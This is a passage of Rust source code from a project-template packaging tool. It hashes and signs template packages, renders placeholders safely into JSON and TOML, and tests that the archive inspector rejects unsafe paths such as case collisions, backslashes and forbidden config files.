    hasher.update(&(manifest.managed_paths.len() as u64).to_le_bytes());
    for mp in &manifest.managed_paths {
        hash_len_prefixed(&mut hasher, mp.as_bytes());
    }
    match wizard_schema_bytes {
        Some(wb) => {
            hasher.update(&[1u8]);
            hash_len_prefixed(&mut hasher, wb);
        }
        None => {
            hasher.update(&[0u8]);
        }
    }
    let mut sorted: Vec<(&str, &[u8])> = scaffold_files
        .iter()
        .map(|(p, b)| (p.as_str(), b.as_slice()))
        .collect();
    sorted.sort_by(|a, b| a.0.cmp(b.0));
    hasher.update(&(sorted.len() as u64).to_le_bytes());
    for (rel_posix, bytes) in sorted {
        hash_len_prefixed(&mut hasher, rel_posix.as_bytes());
        hash_len_prefixed(&mut hasher, bytes);
    }
    if let Some(ref mig) = manifest.migrations
        && !mig.renames.is_empty()
    {
        hasher.update(b"migrations-renames-v1\n");
        hasher.update(&(mig.renames.len() as u64).to_le_bytes());
        for r in &mig.renames {
            hash_len_prefixed(&mut hasher, r.from.as_bytes());
            hash_len_prefixed(&mut hasher, r.to.as_bytes());
        }
    }
    hasher.finalize().to_hex().to_string()
}

fn template_content_blake3_matches(
    expected_b3: &str,
    manifest: &TemplateManifest,
    wizard_schema_bytes: Option<&[u8]>,
    scaffold_files: &[(String, Vec<u8>)],
) -> Option<String> {
    let actual_v2 =
        compute_template_content_blake3(manifest, wizard_schema_bytes, scaffold_files);
    if expected_b3.eq_ignore_ascii_case(&actual_v2) {
        return Some(actual_v2);
    }
    // compat: accept legacy content-v1 digests so already-published packs still verify
    let actual_v1 =
        compute_template_content_blake3_v1_compat(manifest, wizard_schema_bytes, scaffold_files);
    if expected_b3.eq_ignore_ascii_case(&actual_v1) {
        Some(actual_v1)
    } else {
        None
    }
}

fn canonical_tplpkg_signing_message(
    template_id: &str,
    version: &str,
    content_blake3: &str,
) -> String {
    format!("wpmmcc-tplpkg-v1\n{template_id}\n{version}\n{content_blake3}")
}

fn verify_ed25519_b64(pub_b64: &str, msg: &[u8], sig_b64: &str) -> bool {
    let Ok(pub_bytes) = B64.decode(pub_b64.trim().as_bytes()) else {
        return false;
    };
    let Ok(sig_bytes) = B64.decode(sig_b64.trim().as_bytes()) else {
        return false;
    };
    UnparsedPublicKey::new(&ED25519, &pub_bytes)
        .verify(msg, &sig_bytes)
        .is_ok()
}

fn append_in_memory_file<W: std::io::Write>(
    builder: &mut tar::Builder<W>,
    path: &str,
    data: &[u8],
    mode: u32,
) -> Result<(), PmError> {
    let mut header = tar::Header::new_gnu();
    header.set_size(data.len() as u64);
    header.set_mode(sanitize_tplpkg_mode(mode));
    header.set_cksum();
    builder
        .append_data(&mut header, path, data)
        .map_err(|e| PmError::ArchiveError(format!("写入模板元数据 {path} 失败: {e}")))?;
    Ok(())
}

fn collect_template_source_files(canonical_root: &Path) -> Result<Vec<(String, PathBuf)>, PmError> {
    let mut files = Vec::new();
    let walker = WalkDir::new(canonical_root).follow_links(false);
    for entry in walker.into_iter().filter_entry(|e| {
        if e.depth() == 0 {
            return true;
        }
        if e.file_type().is_symlink() {
            return false;
        }
        let Ok(rel) = e.path().strip_prefix(canonical_root) else {
            return false;
        };
        let rel_posix = rel.to_string_lossy().replace('\\', "/");
        !is_workspace_excluded(&rel_posix)
    }) {
        let entry = entry.map_err(|e| PmError::ArchiveError(e.to_string()))?;
        if entry.depth() == 0 || entry.file_type().is_symlink() || !entry.file_type().is_file() {
            continue;
        }
        let rel = entry
            .path()
            .strip_prefix(canonical_root)
            .map_err(|e| PmError::ArchiveError(e.to_string()))?;
        // Workspace traversal uses loose normalize; archive-strict rules apply on `.tplpkg` scan/import.
        let rel_posix = normalize_workspace_rel_path(rel)?;
        if rel_posix == TEMPLATE_LOCK_FILE || is_workspace_excluded(&rel_posix) {
            continue;
        }
        files.push((rel_posix, entry.path().to_path_buf()));
    }
    Ok(files)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum PlaceholderKind {
    String,
    Integer,
    Number,
    Boolean,
    Untyped,
}

#[derive(Debug, Clone, Copy)]
struct PlaceholderEntry<'a> {
    key: &'a str,
    value: &'a str,
    kind: PlaceholderKind,
}

fn build_placeholder_map<'a>(
    project_name: &'a str,
    project_slug: &'a str,
    wizard_fields: &'a [TemplateWizardField],
    answers: &'a BTreeMap<String, String>,
) -> BTreeMap<&'a str, PlaceholderEntry<'a>> {
    let field_types: BTreeMap<&str, PlaceholderKind> = wizard_fields
        .iter()
        .map(|f| {
            let kind = match f.field_type.as_str() {
                "integer" => PlaceholderKind::Integer,
                "number" => PlaceholderKind::Number,
                "boolean" => PlaceholderKind::Boolean,
                "string" | "select" => PlaceholderKind::String,
                _ => PlaceholderKind::Untyped,
            };
            (f.key.as_str(), kind)
        })
        .collect();

    let mut repls = BTreeMap::new();
    for (k, v) in [
        ("project_name", project_name),
        ("PROJECT_NAME", project_name),
        ("project_slug", project_slug),
        ("PROJECT_SLUG", project_slug),
    ] {
        repls.insert(
            k,
            PlaceholderEntry {
                key: k,
                value: v,
                kind: PlaceholderKind::String,
            },
        );
    }
    for (k, v) in answers {
        if matches!(
            k.as_str(),
            "project_name" | "PROJECT_NAME" | "project_slug" | "PROJECT_SLUG"
        ) {
            continue;
        }
        let kind = field_types
            .get(k.as_str())
            .copied()
            .unwrap_or(PlaceholderKind::Untyped);
        repls.insert(
            k.as_str(),
            PlaceholderEntry {
                key: k.as_str(),
                value: v.as_str(),
                kind,
            },
        );
    }
    repls
}

fn match_placeholder<'a>(
    rest: &'a str,
    repls: &BTreeMap<&str, PlaceholderEntry<'a>>,
) -> Option<(usize, PlaceholderEntry<'a>)> {
    let after_open = rest.strip_prefix("{{")?;
    let end = after_open.find("}}")?;
    let key = &after_open[..end];
    if key.contains('\n') || key.contains('\r') || key.contains('"') || key.contains('{') {
        return None;
    }
    repls.get(key).map(|entry| (2 + end + 2, *entry))
}

fn format_bare_integer_literal(val: &str, key: &str) -> Result<String, PmError> {
    val.trim()
        .parse::<i64>()
        .map(|n| n.to_string())
        .map_err(|_| {
            PmError::InvalidParam(format!(
                "模板裸占位符 `{{{{{key}}}}}` 的值 `{val}` 不是有效整数"
            ))
        })
}

fn format_bare_number_literal(val: &str, key: &str) -> Result<String, PmError> {
    let trimmed = val.trim();
    if let Ok(i) = trimmed.parse::<i64>() {
        return Ok(i.to_string());
    }
    let f = trimmed.parse::<f64>().map_err(|_| {
        PmError::InvalidParam(format!(
            "模板裸占位符 `{{{{{key}}}}}` 的值 `{val}` 不是有效数字"
        ))
    })?;
    if !f.is_finite() {
        return Err(PmError::InvalidParam(format!(
            "模板裸占位符 `{{{{{key}}}}}` 的值 `{val}` 必须为有限数字"
        )));
    }
    serde_json::Number::from_f64(f)
        .map(|n| n.to_string())
        .ok_or_else(|| {
            PmError::InvalidParam(format!(
                "模板裸占位符 `{{{{{key}}}}}` 的值 `{val}` 无法序列化为合法数字字面量"
            ))
        })
}

fn format_bare_boolean_literal(val: &str, key: &str) -> Result<String, PmError> {
    match val {
        "true" | "false" => Ok(val.to_string()),
        _ => Err(PmError::InvalidParam(format!(
            "模板裸占位符 `{{{{{key}}}}}` 的值 `{val}` 不是有效布尔值（仅允许 true 或 false）"
        ))),
    }
}

fn format_bare_json_placeholder(entry: PlaceholderEntry<'_>) -> Result<String, PmError> {
    match entry.kind {
        PlaceholderKind::Integer => format_bare_integer_literal(entry.value, entry.key),
        PlaceholderKind::Number => format_bare_number_literal(entry.value, entry.key),
        PlaceholderKind::Boolean => format_bare_boolean_literal(entry.value, entry.key),
        PlaceholderKind::String => serde_json::to_string(entry.value).map_err(PmError::Json),
        PlaceholderKind::Untyped => {
            if matches!(entry.value, "true" | "false") {
                Ok(entry.value.to_string())
            } else if let Ok(n) = format_bare_number_literal(entry.value, entry.key) {
                Ok(n)
            } else {
                Err(PmError::InvalidParam(format!(
                    "模板 JSON 裸占位符 `{{{{{}}}}}` 未声明类型且值 `{}` 不是合法标量字面量",
                    entry.key, entry.value
                )))
            }
        }
    }
}

fn format_bare_toml_placeholder(entry: PlaceholderEntry<'_>) -> Result<String, PmError> {
    match entry.kind {
        PlaceholderKind::Integer => format_bare_integer_literal(entry.value, entry.key),
        PlaceholderKind::Number => format_bare_number_literal(entry.value, entry.key),
        PlaceholderKind::Boolean => format_bare_boolean_literal(entry.value, entry.key),
        PlaceholderKind::String => {
            Ok(format!("\"{}\"", escape_toml_basic_inner(entry.value, false)))
        }
        PlaceholderKind::Untyped => {
            if matches!(entry.value, "true" | "false") {
                Ok(entry.value.to_string())
            } else if let Ok(n) = format_bare_number_literal(entry.value, entry.key) {
                Ok(n)
            } else {
                Err(PmError::InvalidParam(format!(
                    "模板 TOML 裸占位符 `{{{{{}}}}}` 未声明类型且值 `{}` 不是合法标量字面量",
                    entry.key, entry.value
                )))
            }
        }
    }
}

fn escape_json_inner(val: &str) -> String {
    let quoted = serde_json::to_string(val).unwrap_or_else(|_| "\"\"".to_string());
    quoted[1..quoted.len() - 1].to_string()
}

fn escape_toml_basic_inner(val: &str, preserve_newlines: bool) -> String {
    let mut out = String::with_capacity(val.len());
    for ch in val.chars() {
        match ch {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' if preserve_newlines => out.push('\n'),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            '\x08' => out.push_str("\\b"),
            '\x0c' => out.push_str("\\f"),
            c if (c as u32) < 0x20 || (c as u32) == 0x7f => {
                out.push_str(&format!("\\u{:04X}", c as u32));
            }
            c => out.push(c),
        }
    }
    out
}

fn render_json_with_placeholders(
    text: &str,
    repls: &BTreeMap<&str, PlaceholderEntry<'_>>,
) -> Result<String, PmError> {
    let mut out = String::with_capacity(text.len());
    let mut in_string = false;
    let mut escaped = false;
    let mut i = 0usize;
    while i < text.len() {
        let rest = &text[i..];
        let ch = rest.chars().next().unwrap();
        if in_string {
            if escaped {
                out.push(ch);
                escaped = false;
                i += ch.len_utf8();
                continue;
            }
            if ch == '\\' {
                out.push(ch);
                escaped = true;
                i += 1;
                continue;
            }
            if ch == '"' {
                out.push(ch);
                in_string = false;
                i += 1;
                continue;
            }
            if let Some((consumed, entry)) = match_placeholder(rest, repls) {
                out.push_str(&escape_json_inner(entry.value));
                i += consumed;
                continue;
            }
            out.push(ch);
            i += ch.len_utf8();
        } else {
            if ch == '"' {
                out.push(ch);
                in_string = true;
                i += 1;
                continue;
            }
            if let Some((consumed, entry)) = match_placeholder(rest, repls) {
                let bare = format_bare_json_placeholder(entry)?;
                out.push_str(&bare);
                i += consumed;
                continue;
            }
            out.push(ch);
            i += ch.len_utf8();
        }
    }
    Ok(out)
}

fn render_toml_literal_body(
    body: &str,
    multiline: bool,
    repls: &BTreeMap<&str, PlaceholderEntry<'_>>,
) -> String {
    enum Seg<'a> {
        Lit(&'a str),
        Repl(&'a str),
    }
    let mut segs: Vec<Seg<'_>> = Vec::new();
    let mut needs_upgrade = false;
    let mut i = 0usize;
    let mut lit_start = 0usize;
    while i < body.len() {
        let rest = &body[i..];
        if let Some((consumed, entry)) = match_placeholder(rest, repls) {
            let val = entry.value;
            if lit_start < i {
                segs.push(Seg::Lit(&body[lit_start..i]));
            }
            let unsafe_in_lit = if multiline {
                val.contains('\'')
                    || val
                        .chars()
                        .any(|c| c.is_control() && !matches!(c, '\n' | '\r' | '\t'))
            } else {
                val.contains('\'')
                    || val
                        .chars()
                        .any(|c| c == '\n' || c == '\r' || (c.is_control() && c != '\t'))
            };
            if unsafe_in_lit {
                needs_upgrade = true;
            }
            segs.push(Seg::Repl(val));
            i += consumed;
            lit_start = i;
        } else {
            let ch = rest.chars().next().unwrap();
            i += ch.len_utf8();
        }
    }
    if lit_start < body.len() {
        segs.push(Seg::Lit(&body[lit_start..]));
    }

    let mut out = String::with_capacity(body.len() + 8);
    if needs_upgrade {
        let delim = if multiline { "\"\"\"" } else { "\"" };
        out.push_str(delim);
        for seg in segs {
            match seg {
                Seg::Lit(s) => out.push_str(&escape_toml_basic_inner(s, multiline)),
                Seg::Repl(v) => out.push_str(&escape_toml_basic_inner(v, false)),
            }
        }
        out.push_str(delim);
    } else {
        let delim = if multiline { "'''" } else { "'" };
        out.push_str(delim);
        for seg in segs {
            match seg {
                Seg::Lit(s) => out.push_str(s),
                Seg::Repl(v) => out.push_str(v),
            }
        }
        out.push_str(delim);
    }
    out
}

fn render_toml_with_placeholders(
    text: &str,
    repls: &BTreeMap<&str, PlaceholderEntry<'_>>,
) -> Result<String, PmError> {
    let mut out = String::with_capacity(text.len());
    let mut i = 0usize;
    let mut in_comment = false;
    let mut in_basic: Option<bool> = None; // Some(multiline)
    let mut escaped = false;

    while i < text.len() {
        let rest = &text[i..];
        let ch = rest.chars().next().unwrap();
        if in_comment {
            out.push(ch);
            if ch == '\n' {
                in_comment = false;
            }
            i += ch.len_utf8();
            continue;
        }
        if let Some(multiline) = in_basic {
            if escaped {
                out.push(ch);
                escaped = false;
                i += ch.len_utf8();
                continue;
            }
            if ch == '\\' {
                out.push(ch);
                escaped = true;
                i += 1;
                continue;
            }
            if multiline && rest.starts_with("\"\"\"") {
                let extra_quotes = rest[3..]
                    .bytes()
                    .take(2)
                    .take_while(|&b| b == b'"')
                    .count();
                for _ in 0..extra_quotes {
                    out.push_str("\\\"");
                }
                out.push_str("\"\"\"");
                in_basic = None;
                i += 3 + extra_quotes;
                continue;
            }
            if !multiline && ch == '"' {
                out.push('"');
                in_basic = None;
                i += 1;
                continue;
            }
            if let Some((consumed, entry)) = match_placeholder(rest, repls) {
                out.push_str(&escape_toml_basic_inner(entry.value, false));
                i += consumed;
                continue;
            }
            out.push(ch);
            i += ch.len_utf8();
            continue;
        }

        if ch == '#' {
            out.push('#');
            in_comment = true;
            i += 1;
            continue;
        }
        if rest.starts_with("\"\"\"") {
            out.push_str("\"\"\"");
            in_basic = Some(true);
            i += 3;
            continue;
        }
        if ch == '"' {
            out.push('"');
            in_basic = Some(false);
            i += 1;
            continue;
        }
        if let Some(after_open) = rest.strip_prefix("'''") {
            if let Some(close_pos) = after_open.find("'''") {
                let extra_quotes = after_open[close_pos + 3..]
                    .bytes()
                    .take(2)
                    .take_while(|&b| b == b'\'')
                    .count();
                let body = &after_open[..close_pos + extra_quotes];
                out.push_str(&render_toml_literal_body(body, true, repls));
                i += 3 + close_pos + extra_quotes + 3;
            } else {
                out.push_str("'''");
                out.push_str(after_open);
                i = text.len();
            }
            continue;
        }
        if ch == '\'' {
            let after_open = &rest[1..];
            let end_rel = after_open
                .find(['\'', '\n', '\r'])
                .unwrap_or(after_open.len());
            if after_open[end_rel..].starts_with('\'') {
                let body = &after_open[..end_rel];
                out.push_str(&render_toml_literal_body(body, false, repls));
                i += 1 + end_rel + 1;
            } else {
                out.push('\'');
                i += 1;
            }
            continue;
        }
        if let Some((consumed, entry)) = match_placeholder(rest, repls) {
            let bare = format_bare_toml_placeholder(entry)?;
            out.push_str(&bare);
            i += consumed;
            continue;
        }
        out.push(ch);
        i += ch.len_utf8();
    }
    Ok(out)
}

fn validate_rendered_structured_file(rel_posix: &str, bytes: &[u8]) -> Result<(), PmError> {
    let lower = rel_posix.to_ascii_lowercase();
    if lower.ends_with(".json") {
        let text = std::str::from_utf8(bytes).map_err(|_| {
            PmError::InvalidParam(format!(
                "模板渲染后 JSON 文件 `{rel_posix}` 不是合法 UTF-8 文本"
            ))
        })?;
        serde_json::from_str::<serde_json::Value>(text).map_err(|e| {
            PmError::InvalidParam(format!(
                "模板渲染后 JSON 文件 `{rel_posix}` 语法校验失败: {e}"
            ))
        })?;
    } else if lower.ends_with(".toml") {
        let text = std::str::from_utf8(bytes).map_err(|_| {
            PmError::InvalidParam(format!(
                "模板渲染后 TOML 文件 `{rel_posix}` 不是合法 UTF-8 文本"
            ))
        })?;
        wpmmcc_env_providers::toml::from_str::<wpmmcc_env_providers::toml::Value>(text).map_err(
            |e| {
                PmError::InvalidParam(format!(
                    "模板渲染后 TOML 文件 `{rel_posix}` 语法校验失败: {e}"
                ))
            },
        )?;
    }
    Ok(())
}

fn render_template_file_bytes(
    rel_posix: &str,
    raw: &[u8],
    project_name: &str,
    project_slug: &str,
    wizard_fields: &[TemplateWizardField],
    answers: &BTreeMap<String, String>,
) -> Result<Vec<u8>, PmError> {
    let Ok(text) = std::str::from_utf8(raw) else {
        return Ok(raw.to_vec());
    };
    let lower = rel_posix.to_ascii_lowercase();
    if lower.ends_with(".json") {
        let repls = build_placeholder_map(project_name, project_slug, wizard_fields, answers);
        return render_json_with_placeholders(text, &repls).map(String::into_bytes);
    }
    if lower.ends_with(".toml") {
        let repls = build_placeholder_map(project_name, project_slug, wizard_fields, answers);
        return render_toml_with_placeholders(text, &repls).map(String::into_bytes);
    }
    if lower.ends_with(".yml") || lower.ends_with(".yaml") || template_escaping::is_shell(&lower, text) {
        let repls = build_placeholder_map(project_name, project_slug, wizard_fields, answers);
        return template_escaping::render(&lower, text, &repls).map(String::into_bytes);
    }
    Ok(render_placeholders_with_answers(
        raw,
        project_name,
        project_slug,
        answers,
    ))
}

/// IMP-11: single-pass placeholder expansion. Values are never re-scanned, so an
/// answer containing `{{other}}` cannot recursively expand other placeholders.
fn render_placeholders_with_answers(
    raw: &[u8],
    project_name: &str,
    project_slug: &str,
    answers: &BTreeMap<String, String>,
) -> Vec<u8> {
    match std::str::from_utf8(raw) {
        Ok(text) => {
            let mut repls: BTreeMap<&str, &str> = BTreeMap::new();
            repls.insert("project_name", project_name);
            repls.insert("PROJECT_NAME", project_name);
            repls.insert("project_slug", project_slug);
            repls.insert("PROJECT_SLUG", project_slug);
            for (k, v) in answers {
                if matches!(
                    k.as_str(),
                    "project_name" | "PROJECT_NAME" | "project_slug" | "PROJECT_SLUG"
                ) {
                    continue;
                }
                repls.insert(k.as_str(), v.as_str());
            }

            let mut out = String::with_capacity(text.len());
            let mut rest = text;
            while let Some(start) = rest.find("{{") {
                out.push_str(&rest[..start]);
                let after_open = &rest[start + 2..];
                match after_open.find("}}") {
                    Some(end) => {
                        let key = &after_open[..end];
                        if let Some(val) = repls.get(key) {
                            out.push_str(val);
                        } else {
                            out.push_str(&rest[start..start + 2 + end + 2]);
                        }
                        rest = &after_open[end + 2..];
                    }
                    None => {
                        out.push_str(&rest[start..]);
                        rest = "";
                    }
                }
            }
            out.push_str(rest);
            out.into_bytes()
        }
        Err(_) => raw.to_vec(),
    }
}

fn load_project_profile(project_root: &Path) -> ProjectProfile {
    fs::read_to_string(project_root.join("wpmmcc.json"))
        .ok()
        .and_then(|raw| serde_json::from_str::<WpmmccProject>(&raw).ok())
        .map(|p| p.profile)
        .unwrap_or(ProjectProfile::Web)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::atomic_write_bytes;

    struct Guard(PathBuf);
    impl Guard {
        fn new(label: &str) -> Self {
            let p = std::env::temp_dir()
                .join(format!("wpmmcc-tplsig-{label}-{}", Uuid::new_v4().simple()));
            fs::create_dir_all(&p).unwrap();
            Self(p)
        }
    }
    impl Drop for Guard {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.0);
        }
    }

    fn seed_minimal_workspace(root: &Path) {
        fs::create_dir_all(root.join("src")).unwrap();
        atomic_write_bytes(&root.join("AGENTS.md"), b"# AGENTS for {{project_name}}\n").unwrap();
        atomic_write_bytes(
            &root.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n",
        )
        .unwrap();
        atomic_write_bytes(&root.join("src/index.ts"), b"export const v = 1;\n").unwrap();
    }

    fn build_test_tplpkg(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut tar_buf = Vec::new();
        {
            let mut builder = tar::Builder::new(&mut tar_buf);
            for (path, data) in entries {
                append_in_memory_file(&mut builder, path, data, 0o644).unwrap();
            }
            builder.finish().unwrap();
        }
        zstd::stream::encode_all(std::io::Cursor::new(&tar_buf), 3).unwrap()
    }

    fn build_test_tplpkg_typed(
        entries: &[(&str, tar::EntryType, &[u8])],
    ) -> Vec<u8> {
        let mut tar_buf = Vec::new();
        {
            let mut builder = tar::Builder::new(&mut tar_buf);
            for (path, etype, data) in entries {
                let mut header = tar::Header::new_gnu();
                header.set_entry_type(*etype);
                header.set_size(if matches!(etype, tar::EntryType::Regular) {
                    data.len() as u64
                } else {
                    0
                });
                header.set_mode(0o644);
                // Force raw name bytes when `\` is present: on Windows `set_path` succeeds but
                // rewrites `\` → `/`, which would silently drop the backslash rejection case.
                if path.as_bytes().contains(&b'\\') || header.set_path(path).is_err() {
                    let bytes = path.as_bytes();
                    let mut name_field = [0u8; 100];
                    let n = bytes.len().min(100);
                    name_field[..n].copy_from_slice(&bytes[..n]);
                    header.as_gnu_mut().unwrap().name = name_field;
                }
                header.set_cksum();
                builder.append(&header, *data).unwrap();
            }
            builder.finish().unwrap();
        }
        zstd::stream::encode_all(std::io::Cursor::new(&tar_buf), 3).unwrap()
    }

    #[test]
    fn h04_pub01_archive_collisions_exclusions_and_backslash() {
        let manifest_owned = serde_json::to_vec(&TemplateManifest {
            schema_version: "1.0".into(),
            template_id: "t-h04".into(),
            name: "H04".into(),
            version: "1.0.0".into(),
            profile: ProjectProfile::Web,
            primary_category: None,
            category: None,
            description: "h04".into(),
            author: "tester".into(),
            managed_paths: vec!["AGENTS.md".into()],
            created_at: Utc::now().to_rfc3339(),
            content_blake3: None,
            signer_public_key_b64: None,
            signature_b64: None,
            migrations: None,
            extra_unknown_fields: BTreeMap::new(),
        })
        .unwrap();
        let manifest = manifest_owned.as_slice();

        // Duplicate collision_key (case fold) → security_fatal.
        let dup = build_test_tplpkg(&[
            ("template.json", manifest),
            ("scaffold/AGENTS.md", b"# a\n"),
            ("scaffold/agents.md", b"# b\n"),
        ]);
        let dup_prev = inspect_archive_bytes_with_bounds(&dup, TemplateArchiveBounds::default())
            .unwrap()
            .report;
        assert!(
            !dup_prev.safe_to_import,
            "case-folded duplicate must be fatal: {:?}",
            dup_prev.safety_warnings
        );
        assert!(
            dup_prev
                .safety_warnings
                .iter()
                .any(|w| w.contains("重复") || w.contains("碰撞")),
            "warnings={:?}",
            dup_prev.safety_warnings
        );

        // File ↔ directory collision on same collision_key (ASCII fold).
        let dir_collide = build_test_tplpkg_typed(&[
            ("template.json", tar::EntryType::Regular, manifest),
            ("scaffold/agents.md", tar::EntryType::Directory, b""),
            ("scaffold/AGENTS.md", tar::EntryType::Regular, b"# agents\n"),
        ]);
        let dir_prev =
            inspect_archive_bytes_with_bounds(&dir_collide, TemplateArchiveBounds::default())
                .unwrap()
                .report;
        assert!(!dir_prev.safe_to_import);

        // Backslash in archive path → fatal (no silent convert).
        let slash = build_test_tplpkg_typed(&[
            ("template.json", tar::EntryType::Regular, manifest),
            ("scaffold/a\\b.txt", tar::EntryType::Regular, b"x"),
        ]);
        let slash_prev =
            inspect_archive_bytes_with_bounds(&slash, TemplateArchiveBounds::default())
                .unwrap()
                .report;
        assert!(!slash_prev.safe_to_import);
        assert!(
            slash_prev
                .safety_warnings
                .iter()
                .any(|w| w.contains("反斜杠")),
            "warnings={:?}",
            slash_prev.safety_warnings
        );

        // scaffold/.mcp.json must fail preview (not silent import skip).
        let mcp = build_test_tplpkg(&[
            ("template.json", manifest),
            ("scaffold/AGENTS.md", b"# ok\n"),
            ("scaffold/.mcp.json", br#"{"mcpServers":{}}"#),
        ]);
        let mcp_prev = inspect_archive_bytes_with_bounds(&mcp, TemplateArchiveBounds::default())
            .unwrap()
            .report;
        assert!(
            !mcp_prev.safe_to_import,
            "scaffold/.mcp.json must be security_fatal at preview"
        );
        assert!(
            mcp_prev
                .safety_warnings
                .iter()
                .any(|w| w.contains("禁止路径")),
            "warnings={:?}",
            mcp_prev.safety_warnings
        );

        // Case-folded agent config + .GIT under scaffold.
        let git = build_test_tplpkg(&[
            ("template.json", manifest),
            ("scaffold/AGENTS.md", b"# ok\n"),
            ("scaffold/.GIT/config", b"[core]\n"),
        ]);
        let git_prev = inspect_archive_bytes_with_bounds(&git, TemplateArchiveBounds::default())
            .unwrap()
            .report;
        assert!(!git_prev.safe_to_import);
    }

    #[test]
    fn floating_image_ref_detection() {
        assert!(is_floating_image_ref("nginx"));
        assert!(is_floating_image_ref("nginx:latest"));
        assert!(is_floating_image_ref(
            "ghcr.io/umami-software/umami:postgresql-latest"
        ));
        assert!(!is_floating_image_ref("nginx:1.27-alpine"));
        assert!(!is_floating_image_ref(
            "nginx@sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
        ));
        let files = vec![(
            "deploy/docker-compose.yml".to_string(),
            b"services:\n  web:\n    image: redis:latest\n".to_vec(),
        )];
        let hits = collect_floating_image_refs(&files);
        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].1, "redis:latest");
    }

    #[test]
    fn validate_template_static_and_instantiate_pass() {
        let g = Guard::new("validate-lb");
        let src = g.0.join("src");
        fs::create_dir_all(&src).unwrap();
        seed_minimal_workspace(&src);
        let pkg = g.0.join("demo.tplpkg");
        let manifest = pack_template(
            &src,
            &pkg,
            "validate-demo",
            "Validate Demo",
            "1.0.0",
            "validate harness",
        )
        .unwrap();
        assert_eq!(manifest.template_id, "validate-demo");

        let static_rep =
            validate_template(&pkg, TemplateValidationLevel::Static, &BTreeMap::new()).unwrap();
        assert!(static_rep.passed, "{:?}", static_rep.errors);
        assert_eq!(static_rep.bundle.level, TemplateValidationLevel::Static);
        assert!(static_rep.bundle.recipe_valid);
        assert!(!static_rep.bundle.package_sha256.is_empty());

        let lb_rep = validate_template(
            &pkg,
            TemplateValidationLevel::Instantiate,
            &BTreeMap::new(),
        )
        .unwrap();
        assert!(lb_rep.passed, "{:?}", lb_rep.errors);
        assert_eq!(lb_rep.bundle.level, TemplateValidationLevel::Instantiate);
        assert_eq!(lb_rep.bundle.package_sha256, static_rep.bundle.package_sha256);

        // Without WPMMCC_VALIDATE_LC_SMOKE=1, L-C stays Fail-Closed (CI=true alone is not enough).
        let lc_rep =
            validate_template(&pkg, TemplateValidationLevel::EnvLive, &BTreeMap::new()).unwrap();
        assert!(!lc_rep.passed, "L-C without smoke opt-in must Fail-Closed");
        assert!(!lc_rep.errors.is_empty());
    }

    #[test]
    fn agt01_ci_true_alone_does_not_enable_lc_smoke() {
        // Pure-function check: CI env is intentionally ignored by lc_smoke_enabled_from_env.
        assert!(
            !lc_smoke_enabled_from_env(None),
            "missing WPMMCC_VALIDATE_LC_SMOKE must not enable smoke (even if CI=true in process)"
        );
        assert!(!lc_smoke_enabled_from_env(Some("0")));
        assert!(!lc_smoke_enabled_from_env(Some("false")));
        assert!(lc_smoke_enabled_from_env(Some("1")));
        assert!(lc_smoke_enabled_from_env(Some("true")));
        assert!(lc_smoke_enabled_from_env(Some("YES")));
    }

    #[test]
    fn lc_does_not_treat_a_compose_subset_as_the_whole_recipe() {
        let raw = r#"
schema_version = "1.0"
profile = "ai-llm"

[[services]]
id = "db"
label = "Database"
provider = "docker-compose"
compose_file = "compose.yaml"

[[services]]
id = "model"
label = "Local model"
provider = "ollama"
"#;
        let mut recipe = wpmmcc_env_providers::parse_and_validate_workspace_recipe(raw).unwrap();
        let error = select_env_live_services(&recipe.services).unwrap_err();
        assert!(error.to_string().contains("必需服务 `model`"));
        recipe.services[1].optional = true;
        let selected = select_env_live_services(&recipe.services).unwrap();
        assert_eq!(selected.len(), 1);
        assert_eq!(selected[0].id, "db");
        recipe.services[1].id = "db".into();
        assert!(select_env_live_services(&recipe.services).is_err());
    }

    fn repack_tplpkg_with_mutation(
        src_tplpkg: &Path,
        dst_tplpkg: &Path,
        mutate_fn: impl Fn(&str, &mut Vec<u8>),
    ) {
        let raw = fs::read(src_tplpkg).unwrap();
        let decoder = zstd::stream::Decoder::new(raw.as_slice()).unwrap();
        let mut archive = tar::Archive::new(decoder);

        let mut entries: Vec<(String, Vec<u8>)> = Vec::new();
        for entry_res in archive.entries().unwrap() {
            let mut entry = entry_res.unwrap();
            let path = entry.path().unwrap().to_string_lossy().replace('\\', "/");
            if entry.header().entry_type().is_dir() {
                continue;
            }
            let mut buf = Vec::new();
            entry.read_to_end(&mut buf).unwrap();
            mutate_fn(&path, &mut buf);
            entries.push((path, buf));
        }

        let out_file = File::create(dst_tplpkg).unwrap();
        let encoder = zstd::stream::Encoder::new(out_file, 3).unwrap();
        let mut builder = tar::Builder::new(encoder);
        for (path, data) in entries {
            append_in_memory_file(&mut builder, &path, &data, 0o644).unwrap();
        }
        builder.into_inner().unwrap().finish().unwrap();
    }

    #[test]
    fn signed_tplpkg_verifies_imports_and_blocks_single_byte_tampering_and_unsigned() {
        let g = Guard::new("p0-4");
        let src_dir = g.0.join("src");
        fs::create_dir_all(&src_dir).unwrap();
        seed_minimal_workspace(&src_dir);

        // (a) Signed .tplpkg previews with signature_verified == true and imports cleanly
        let rng = SystemRandom::new();
        let pkcs8 = Ed25519KeyPair::generate_pkcs8(&rng).unwrap();
        let kp = Ed25519KeyPair::from_pkcs8(pkcs8.as_ref()).unwrap();
        let expected_pub = B64.encode(kp.public_key().as_ref());

        let signed_pkg = g.0.join("signed.tplpkg");
        let manifest = pack_template_signed(
            &src_dir,
            &signed_pkg,
            "signed-starter",
            "Signed Starter",
            "1.0.0",
            "Ed25519 signed package",
            Some(pkcs8.as_ref()),
        )
        .unwrap();
        assert!(manifest.content_blake3.is_some());
        assert_eq!(manifest.signer_public_key_b64.as_deref(), Some(expected_pub.as_str()));
        assert!(manifest.signature_b64.is_some());

        let preview = preview_template(&signed_pkg).unwrap();
        assert!(preview.safe_to_import);
        assert!(preview.signature_verified);
        assert_eq!(
            preview.signer_public_key_b64.as_deref(),
            Some(expected_pub.as_str())
        );

